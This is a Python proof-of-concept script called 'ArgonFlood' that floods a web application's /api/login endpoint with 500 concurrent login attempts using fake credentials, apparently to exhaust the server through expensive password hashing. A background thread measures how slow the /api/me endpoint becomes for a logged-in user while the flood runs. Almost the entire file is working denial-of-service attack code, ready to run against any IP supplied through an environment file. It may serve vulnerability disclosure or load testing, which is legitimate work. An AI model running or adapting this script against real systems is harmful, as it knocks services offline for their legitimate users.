# === IMPORTS === #

import os
import sys
import time
import pyotp
import httpx
import asyncio
import requests
import threading
import subprocess
from pwn import log
from dotenv import load_dotenv, set_key

# === VARIABLES === #

SECRETS = load_dotenv()

# Load env variables to local variables

URL = os.getenv("IP")
ADMIN_MAIL = os.getenv("ADMIN_MAIL")
ADMIN_PASS = os.getenv("ADMIN_PASS")

# === FUNCTIONS === #

def print_banner():
  print("""
\033[94m  █████╗ ██████╗  ██████╗  ██████╗ ███╗   ██╗\033[91m███████╗██╗      ██████╗  ██████╗ ██████╗ \033[0m
\033[94m ██╔══██╗██╔══██╗██╔════╝ ██╔═══██╗████╗  ██║\033[91m██╔════╝██║     ██╔═══██╗██╔═══██╗██╔══██╗\033[0m
\033[94m ███████║██████╔╝██║  ███╗██║   ██║██╔██╗ ██║\033[91m█████╗  ██║     ██║   ██║██║   ██║██║  ██║\033[0m
\033[94m ██╔══██║██╔══██╗██║   ██║██║   ██║██║╚██╗██║\033[91m██╔══╝  ██║     ██║   ██║██║   ██║██║  ██║\033[0m
\033[94m ██║  ██║██║  ██║╚██████╔╝╚██████╔╝██║ ╚████║\033[91m██║     ███████╗╚██████╔╝╚██████╔╝██████╔╝\033[0m
\033[94m ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝  ╚═════╝ ╚═╝  ╚═══╝\033[91m╚═╝     ╚══════╝ ╚═════╝  ╚═════╝ ╚═════╝ \033[0m

                                   \033[95mdesigned by foxploit\033[0m
  """)

def Argon_Flood():
  argon = log.progress("Executing ArgonFlood PoC")
  stop_event = threading.Event()

  async def DoS_PoC():
    N = 500
    limits = httpx.Limits(max_connections=N, max_keepalive_connections=N)
    timeout = httpx.Timeout(60.0)

    async def attack(client, i):
        email = f"ArgonFlood-{i}@ArgonFlood.com"
        password = f"ArgonFlood-Password-{i}@@##"
        t0 = time.perf_counter()
        r = await client.post(f"http://{URL}:8080/api/login", json={"email": email, "password": password})
        return r.status_code, time.perf_counter() - t0

    async with httpx.AsyncClient(limits=limits, timeout=timeout) as client:
        t0 = time.perf_counter()
        results = await asyncio.gather(*[attack(client, i) for i in range(N)], return_exceptions=True)
        total = time.perf_counter() - t0

    stop_event.set()           # corta el watcher YA
    argon.success(f"\033[92mArgonFlood PoC finished ({total:.2f}s for {N} requests)\033[0m")  # cierra el spinner YA

  def User_Stats():
    argon_session = requests.Session()
    argon_session.post(f"http://{URL}:8080/api/login", json={"email": "ArgonFloodUser@ArgonFlood.com", "password": ADMIN_PASS})
    while not stop_event.is_set():
      try:
        r = argon_session.get(f"http://{URL}:8080/api/me")
        elapsed = r.elapsed.total_seconds()
        if elapsed >= 1:
          log.success(f"User Response Time Stats: \033[92m{r.elapsed.total_seconds():.4f}s\033[0m")
        else:
          log.info(f"User Response Time Stats: {r.elapsed.total_seconds():.4f}s")
      except requests.RequestException as e:
        log.info(f"Error: {e}")
      stop_event.wait(0.5)

  t = threading.Thread(target=User_Stats, daemon=True)
  t.start()
  asyncio.run(DoS_PoC())
  t.join(timeout=2)

if __name__ == "__main__":
  print_banner()
  #admin_session, tokens = admin_login()
  #create_test_user(admin_session, tokens)
  Argon_Flood()
